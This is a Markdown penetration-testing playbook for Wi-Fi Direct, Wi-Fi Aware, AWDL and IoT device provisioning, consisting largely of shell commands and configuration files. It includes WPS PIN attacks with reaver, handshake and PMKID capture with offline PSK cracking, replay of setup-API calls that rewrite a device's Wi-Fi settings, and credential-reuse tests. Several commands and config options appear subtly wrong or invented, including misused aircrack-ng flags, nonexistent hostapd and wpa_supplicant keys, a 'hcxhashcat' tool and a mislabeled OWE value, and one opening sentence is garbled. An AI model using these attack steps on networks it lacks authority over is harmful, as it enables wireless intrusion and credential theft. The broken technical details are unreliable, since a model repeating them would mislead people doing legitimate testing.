# Wi-Fi Direct, Wi-Fi Aware, AWDL and IoT Provisioning — Field Playbook

**Scope:** only hardware you own or are explicitly authorized to test. Each transport below needs its own preconditions; they are not interchangeable.

| Transport | Discovery mechanism | Group/link model | What to test |
|---|---|---|---|
| Wi-Fi Direct (P2P) | P2P Public Action frames (cat 8), WPS | Group Owner (GO) acts as AP for the group | GO role, WPS method, RSN/AKM in group, services exposed |
| Wi-Fi Aware (NAN) | NAN element (ID 221), service subscription | No GO; NAN Data Path (NDP) | Published service data, peer authorization, NDP security mode |
| AWDL (Apple) | BLE-assisted discovery + AWDL mgmt frames | Peer-to-peer link, no AP | Link presence vs. actual app-layer acceptance |
| IoT provisioning | SoftAP / BLE / WPS / DPP / vendor radio | Temporary setup transport → real WLAN | Credential transport, setup API auth, AP teardown, LAN reachability |

Key rule: a device name, SSID, or service announcement is a discovery hint, not identity proof. An encrypted link protects traffic only after peer selection is done wrong; test peer selection separately from link protection.

---

## Preflight: radio capability and modes

**When to use:** before every technique below — each has hard driver/mode requirements.

**Preconditions:** root; `iw`, `wpa_supplicant`, `wpa_cli`, `hostapd`; `iw`/`nl80211` driver; an adapter whose chipset supports `Supported interface combinations: * #{ managed }` **and** AP mode (P2P GO and SoftAP both need AP mode). Two adapters if you need capture plus a live P2P group on one channel.

1. Enumerate radios and their modes:

```bash
iw list | sed -n '/Supported interface combinations/,/valid interface combinations/p'
iw dev
ip -br link
```

2. Confirm AP + monitor concurrency. If `#{ managed }` is the only line, P2P GO and SoftAP roles will fail with `interface wlan0: AP mode not supported`.

3. Create a dedicated monitor interface (separate card) for capture:

```bash
sudo ip link set wlan1 down
sudo iw dev wlan1 set monitor otherbss
sudo ip link set wlan1 up
sudo airmon-ng
```

4. Keep the working card in managed mode; monitor mode cannot host a P2P group:

```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type managed
sudo ip link set wlan0 up
```

---

## Wi-Fi Direct: bring up a Group Owner

**When to use:** you want a real P2P group (GO + client) to observe discovery, WPS pairing, and the group's protection.

**Preconditions:** adapter with AP mode support; `hostapd` ≥ 2.1 with `p2p_go` support (`hostapd -v`); channel free in your regulatory domain; `wpa_supplicant`/`wpa_cli` on the peer card.

1. Write the GO config. `p2p_go=1` is what makes hostapd the Group Owner instead of a plain AP:

```
# hostapd-p2p.conf
interface=wlan0
driver=nl80211
ssid=DIRECT-aa-SuiseiDev
hw_mode=g
channel=6
ieee80211n=1
wmm_enabled=1
auth_algs=1
wpa=2
wpa_passphrase=suiseip2p2024
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
p2p_go=1
wps_pushbutton=1
ctrl_interface=/var/run/hostapd
```

2. Start it in the foreground and read the P2P lines:

```bash
sudo hostapd -d hostapd-p2p.conf 2>&1 | tee go.log
grep -Ei 'p2p|wps|beacon' go.log
```

Expected: `P2P GO active`, WPS IE advertised in the beacon.

3. Confirm the interface is now an AP and the group channel is fixed:

```bash
iw dev wlan0 info
iw dev wlan0 station dump
```

---

## Wi-Fi Direct: join the group from a second peer

**When to use:** you need the client side of a P2P handshake to validate pairing and to reach services the GO exposes.

**Preconditions:** second adapter, managed mode, same regulatory domain; the GO above is running.

1. Write the peer config. `p2p_pairing_method=pbc` selects WPS Push Button; `pin` selects WPS PIN:

```
# supplicant-p2p.conf
ctrl_interface=/var/run/wpa_supplicant
update_config=1
device=wlan0
country=US
ap_scan=1
p2p_go_ht40=1
p2p_scan_retries=5
p2p_peer_scan_try_count=5
p2p_pairing_method=pbc
p2p_passphrase=suiseip2p2024
p2p_connect_go=1
```

2. Start the peer and drive discovery interactively:

```bash
sudo wpa_supplicant -dd -D nl80211 -c supplicant-p2p.conf -i wlan0 &
sudo wpa_cli -i wlan0 p2p_find
sudo wpa_cli -i wlan0 p2p_peer_list
```

3. Trigger the group formation against the target peer (use the GO's address from `p2p_peer_list`):

```bash
sudo wpa_cli -i wlan0 p2p_connect <peer-mac> pbc
sudo wpa_cli -i wlan0 p2p_group_list
sudo wpa_cli -i wlan0 status
```

4. PIN variant, if the GO uses WPS PIN:

```bash
sudo wpa_cli -i wlan0 p2p_connect <peer-mac> pin 12345670
```

5. Enumerate what the group exposes once the link is up:

```bash
ip -br addr
ip route
sudo nmap -sS -Pn -p- --open <go-ip>
```

---

## Wi-Fi Direct: verify discovery, pairing, and protection from the air

**When to use:** when the operator cannot rely on the target's own UI, or when you must prove whether discovery data and link crypto are as expected.

**Preconditions:** monitor interface up on the same channel as the group (channel 6 for the GO config above); `tshark`.

1. Capture the whole handshake:

```bash
sudo airmon-ng start wlan1
sudo tcpdump -i wlan1 -s 0 -w p2p.pcap
```

2. Confirm P2P discovery frames are present (P2P Public Action = management category 8):

```bash
tshark -r p2p.pcap -Y 'wlan_mgt.fixed.category_code == 8' -T fields -e wlan.sa -e wlan.da | sort | uniq -c
```

3. Read the advertised P2P device name and the WPS method that was actually negotiated:

```bash
tshark -r p2p.pcap -Y 'wps.body.request' -T fields -e wps.body.request.device_name -e wps.body.request.config_methods
tshark -r p2p.pcap -Y 'wps.body.response' -T fields -e wps.body.response.device_name
```

4. Check the group's actual AKMs. `2` = PSK, `8` = SAE, `16` = OWE (open/WPA3-only group):

```bash
tshark -r p2p.pcap -Y 'wlan.rsn.akms.type' -T fields -e wlan.sa -e wlan.rsn.akms.type
```

5. If the group is OWE or otherwise unencrypted, traffic is plaintext — confirm by reading a frame's payload:

```bash
tshark -r p2p.pcap -Y 'wlan.fc.type_subtype == 0x0800' -T fields -e wlan.sa -e data.data | head
```

6. Persistent-group reuse (no re-pairing on reconnect) is expected in Wi-Fi Direct. Note whether the second association reused a saved group:

```bash
sudo wpa_cli -i wlan0 p2p_group_list
grep -E 'GO |persistent|ssid' /var/log/wpa_supplicant.log
```

---

## Wi-Fi Direct: abuse/attack surface inside the group

**When to use:** after the group is up, to test whether the group grants anything beyond what the home WLAN would.

**Preconditions:** group established (previous section); `nmap`, `arp-scan`.

1. Map the group's subnet and hosts from the peer side:

```bash
sudo arp-scan --localnet --interface=wlan0
ip neigh
```

2. Compare group reachability against the trusted LAN: a P2P group should normally not route to the home LAN. If it does, that is the finding.

```bash
ip route
sudo nmap -sn -e wlan0 <lan-subnet>
```

3. Test whether the GO still answers management queries that a plain client should not need:

```bash
sudo iw dev wlan0 scan | grep -E 'SSID|RSN' | head -40
```

4. Attempt group teardown / peer eviction to test if the GO re-validates peers:

```bash
sudo wpa_cli -i wlan0 p2p_remove_client <peer-mac>
sudo wpa_cli -i wlan0 p2p_disconnect
```

---

## Wi-Fi Aware (NAN): discover published services

**When to use:** the target advertises NAN (typically Android "Wi-Fi Aware" / Nearby), and no P2P group exists. There is no GO and no WPS here.

**Preconditions:** capture-capable adapter; target's Aware radios are usually only active while a screen-share/nearby-share/companion session is open, so the app must be foregrounded on the target; `tshark` with the `nan` dissector (Wireshark ≥ 3.4).

1. Capture with the monitor interface on the active channel (chassis may hop; use channel hopping if the target uses a "social channel"):

```bash
sudo tcpdump -i wlan1 -s 0 -w nan.pcap
```

2. Confirm NAN elements exist (NAN Service Discovery element ID 221):

```bash
tshark -r nan.pcap -Y 'wlan.tag.number == 221' -T fields -e frame.number -e wlan.sa
```

3. Dump the element bytes to read the service name / service hash published by the target:

```bash
tshark -r nan.pcap -Y 'wlan.tag.number == 221' -x | head -80
```

4. Read the subscribed service names the other side requested (same element type, different sub-attributes):

```bash
tshark -r nan.pcap -T fields -e nan.service.name -e nan.service.hash 2>/dev/null | sort -u
```

If your `tshark` build lacks the `nan.*` fields, fall back to hex dumping and string extraction:

```bash
tshark -r nan.pcap -x | grep -Eo '[ -~]{4,}' | sort -u
```

5. Determine whether an NDP was opened and how it was protected. NDP setup is carried in NAN "Data Path" attributes; look for the security mode field and confirm an open/unauthenticated NDP:

```bash
tshark -r nan.pcap -T fields -e nan.security_mode -e nan.data_path_id 2>/dev/null | sort | uniq -c
```

6. Test whether the NDP offers IP services once established (from the peer that opened it):

```bash
ip -br addr
sudo nmap -sS -Pn -p- --open <peer-ip>
```

Finding to record: an open NDP (security mode = open/insecure) even though the app layer performs its own authorization.

---

## AWDL (Apple Wireless Direct Link)

**When to use:** target is Apple hardware (iPhone/iPad/Mac) and AirDrop or Nearby Share is in play.

**Preconditions:** macOS host or a capture card on the AWDL channel; AWDL frames are short-lived and use a rotating MAC per AWDL cycle, so filter by behavior, not by a fixed source MAC.

1. Confirm the AWDL interface exists on an Apple host and note that its presence proves capability only, not that a transfer was accepted:

```bash
ifconfig awdl0
ifconfig | grep -i awdl
```

2. Capture AWDL traffic (macOS host, no monitor mode needed):

```bash
sudo tcpdump -i awdl0 -s 0 -w awdl.pcap
```

3. From a non-Apple capture card, filter Apple-proprietary management frames that carry AWDL elements:

```bash
tshark -r awdl.pcap -Y 'wlan.fc.type_subtype == 0 && wlan.sa contains 00:17:f2' -T fields -e frame.number -e wlan.sa -e wlan.da | head -40
```

4. Identify AWDL Service Response / presence-flag elements by dumping the vendor data of the candidate frames:

```bash
tshark -r awdl.pcap -Y 'wlan.sa contains 00:17:f2' -x | grep -Eo '[0-9a-f]{4} [0-9a-f]{4} [0-9a-f]{4}' | head -40
```

5. Scope the test correctly: AirDrop's protection is at the application layer, and acceptance depends on the target user's contact settings ("Everyone for 10 Minutes" / "Only Contacts"). Verify the app-layer gate, not the link:

```bash
tshark -r awdl.pcap -T fields -e ipv6.src -e ipv6.dst -e tcp.dstport | sort -u
```

6. Record the negative finding explicitly: `awdl0` present ≠ file accepted ≠ compromise.

---

## IoT provisioning: enumerate setup transports

**When to use:** a new/unconfigured camera, plug, hub, or printer is in scope, or you need to see whether a previously-provisioned device reopens a setup AP.

**Preconditions:** adapter in managed mode; `nmcli`; target's setup AP is usually broadcast only during a provisioning window or after a factory reset; never assume the setup AP is Wi-Fi Direct.

1. Sweep for candidate setup SSIDs, including hidden and vendor-prefixed ones:

```bash
sudo nmcli device wifi rescan
sudo nmcli -f IN-USE,SSID,BSSID,SECURITY,SIGNAL dev wifi list
sudo iw dev wlan0 scan | grep -E 'SSID|BSSID|WPA|RSN' | head -80
```

2. Flag open candidates (no `WPA:`/`RSN:` block in the scan output):

```bash
sudo iw dev wlan0 scan | awk '/^BSS |SSID:/{ssid=$0} /^$/{if (ssid != "") {print ssid; ssid=""}}' | head -60
```

3. Inspect the beacon of one candidate directly to confirm it is a plain AP (not P2P GO, not AWDL):

```bash
sudo iw dev wlan0 scan | sed -n '/^BSS/,/^$/p'
```

Decision rule: SSID beginning with `DIRECT-` suggests a Wi-Fi Direct group; an Apple OUI beacon with AWDL elements suggests AWDL; anything else with a vendor-ish SSID (`TP-Link_`, `HUE-`, `-Setup`, `Eve`, etc.) is a SoftAP.

---

## IoT provisioning: join the setup AP and attack the setup API

**When to use:** you have joined the temporary setup network.

**Preconditions:** target's setup AP is live; your station interface has a DHCP lease; `nmap`, `tshark`.

1. Join the setup network (open SSID):

```bash
sudo nmcli device wifi connect "<setup-ssid>" --timeout 30
ip -br addr
ip route
```

2. For a WPA2-protected setup AP, supply the vendor's default or printed key:

```bash
sudo wpa_supplicant -B -i wlan0 -c /tmp/setup.conf
printf 'network={\n  ssid="%s"\n  psk="%s"\n}\n' "<setup-ssid>" "<setup-key>" > /tmp/setup.conf
sudo wpa_supplicant -B -i wlan0 -c /tmp/setup.conf
```

3. Enumerate the setup interface's listening services (avoid port 0/dummy ranges):

```bash
sudo nmap -sS -Pn -p 1-10000,20000-20100,49152-65535 --open <gateway-ip>
```

4. Fingerprint the setup service and check for unauthenticated endpoints:

```bash
curl -sk -i http://<gateway-ip>/
curl -sk -i https://<gateway-ip>/
```

5. Confirm whether the setup API requires authentication. Test the first request with no credentials, then with junk, and compare status codes and bodies:

```bash
curl -sk -o /dev/null -w '%{http_code}\n' http://<gateway-ip>/api/v1/status
curl -sk -o /dev/null -w '%{http_code}\n' -H 'Authorization: Bearer invalid' http://<gateway-ip>/api/v1/status
```

6. Check whether the setup API exposes LAN-side actions that move the device onto the trusted network (proxy/reconnect/config-write). Confirm the request format from the app's own traffic, then replay:

```bash
curl -sk -X POST -H 'Content-Type: application/json' -d '{"ssid":"<lan-ssid>","psk":"<lan-pass>"}' http://<gateway-ip>/api/v1/wifi
```

7. Check whether the appliance remains reachable on its setup interface after it joined the real WLAN (dual-homed / bridged):

```bash
sudo nmap -sn -e wlan0 <lan-subnet>
sudo arp-scan --localnet --interface=wlan0
```

---

## IoT provisioning: determine how credentials are transported

**When to use:** you must decide whether the home SSID/PSK travels in the clear, and whether the app authenticates the appliance.

**Preconditions:** capture on the setup link (monitor interface on the AP's channel, or `tcpdump` on the joined interface).

1. Capture provisioning traffic end-to-end:

```bash
sudo tcpdump -i wlan0 -s 0 -w setup.pcap
```

2. Look for the credentials leaving in the clear:

```bash
tshark -r setup.pcap -Y 'http.request' -T fields -e http.request.method -e http.request.uri -e http.file_data
tshark -r setup.pcap -x | grep -Ei 'ssid|psk|passphrase|password|wifi' | head -40
```

3. If the app uses its own TLS tunnel, check certificate validation instead of plaintext:

```bash
tshark -r setup.pcap -Y 'tls.handshake.certificate' -T fields -e x509sat.uTF8String -e x509ce.dNSName
```

4. Verify whether the appliance identity is pinned. Capture the certificate chain and compare it across two runs: a changing self-signed CN (or no CN at all) with no pinning in the app means the setup channel offers no appliance authentication.

```bash
tshark -r setup.pcap -Y 'tls.handshake' -T fields -e tls.handshake.type | sort | uniq -c
```

5. Conclusion rule: an open setup AP is not automatically a plaintext-credential bug; a WPA2 setup AP is not proof of an authenticated setup API. Test the app-layer channel in both directions.

---

## IoT provisioning: post-setup checks

**When to use:** after the device has been moved onto the real WLAN.

**Preconditions:** device provisioned; the target LAN is in scope.

1. Does the temporary AP disappear? Rescan and compare the SSID list before and after:

```bash
sudo nmcli device wifi rescan
sudo nmcli -f SSID,BSSID,SECURITY dev wifi list | grep -i "<setup-ssid>"
```

2. Do old pairing credentials still work? Try the setup AP key and any per-device pairing token against the real WLAN:

```bash
printf 'network={\n  ssid="%s"\n  psk="%s"\n}\n' "<lan-ssid>" "<old-psk>" > /tmp/replay.conf
sudo wpa_supplicant -B -t 20 -i wlan0 -c /tmp/replay.conf
sudo wpa_cli -i wlan0 status | grep -E 'ssid|wpa_state'
```

3. Does the device expose a management interface on the trusted LAN (telnet, unauthenticated HTTP, debug port)?

```bash
sudo nmap -sS -Pn -p 22,23,80,443,8080,8443,5555,9535 --open <device-ip>
```

4. Does the device still accept unauthenticated local API calls from the trusted LAN? Compare with the setup-side result:

```bash
curl -sk -o /dev/null -w '%{http_code}\n' http://<device-ip>/
```

---

## WPS as a fallback path

**When to use:** the target exposes WPS (P2P GO with `wps_pushbutton=1`, or a consumer router/AP), and you want to test the pairing mechanism itself.

**Preconditions:** WPS enabled (vendor-dependent; some models expose the IE but reject all methods), WPS PIN derivable or PBC physically triggerable, `reaver`/`wps` tooling, and the adapter must not be in monitor mode for association.

1. Confirm WPS is advertised:

```bash
sudo iw dev wlan0 scan | sed -n '/^BSS/,/^$/p' | grep -A3 'WPS:'
```

2. Attempt the PIN flow against a specific BSSID (authorized targets only):

```bash
sudo reaver -i wlan0 -b <bssid> -v
sudo reaver -i wlan0 -b <bssid> -p 12345670 --no-nack
```

3. PBC flow, if you can trigger the button on the device:

```bash
sudo wps_cli -a 2 -d 3
sudo wps_cli -a 2 -B
```

4. Read the negotiated crypto afterwards — WPS hands out a derived PSK, so a successful pairing yields the group PSK directly:

```bash
cat /etc/wpa_supplicant/p2p_supplicant.conf
sudo wpa_cli -i wlan0 p2p_list
```

---

## Passive credential material from 4-way handshakes

**When to use:** the P2P group or SoftAP uses WPA2-PSK and you want the derived key rather than a guess.

**Preconditions:** capture of a full EAPOL 4-way handshake on the link; `hcxtools`/`hcxpcapngtool` or `aircrack-ng`; for PMKID, `hcxdumptool` with a card in monitor mode.

1. Capture the handshake on the group link:

```bash
sudo airmon-ng start wlan1
sudo aircrack-ng -w p2p.pcap -b <go-bssid> -J handshake.hc22000
```

2. Confirm a PMKID was learned without a full handshake (only where the implementation allows it):

```bash
sudo hcxdumptool -i wlan1 -w pmkid.pcapng --enable_status=15
hcxpcapngtool -i pmkid.pcapng -o pmkid.hash
```

3. Recover the PSK offline:

```bash
hcxhashcat -m 22000 handshake.hc22000
```

4. Validate the recovered PSK against the live group — a mismatch means the handshake was from another group or the PSK is derived per session:

```bash
printf 'network={\n  ssid="DIRECT-aa-SuiseiDev"\n  psk="%s"\n}\n' "<recovered-psk>" > /tmp/val.conf
sudo wpa_supplicant -B -t 20 -i wlan0 -c /tmp/val.conf
sudo wpa_cli -i wlan0 status | grep wpa_state
```

---

## Cleanup

**When to use:** always, at the end of a module, to avoid leaving a rogue GO or setup AP on the air.

1. Stop the GO and peer, remove the group and the saved network:

```bash
sudo wpa_cli -i wlan0 p2p_disconnect
sudo wpa_cli -i wlan0 remove_network 1
sudo killall wpa_supplicant
sudo pkill -f 'hostapd -d'
```

2. Return radios to managed/monitor baseline and flush state:

```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type managed
sudo ip link set wlan0 up
sudo rm -f /var/run/wpa_supplicant/wlan0* /var/run/hostapd/wlan0* /tmp/setup.conf /tmp/replay.conf /tmp/val.conf
```

3. Confirm nothing is still beaconing:

```bash
sudo iw dev wlan0 scan | grep -E 'SSID: DIRECT-'
sudo pgrep -a hostapd wpa_supplicant
```
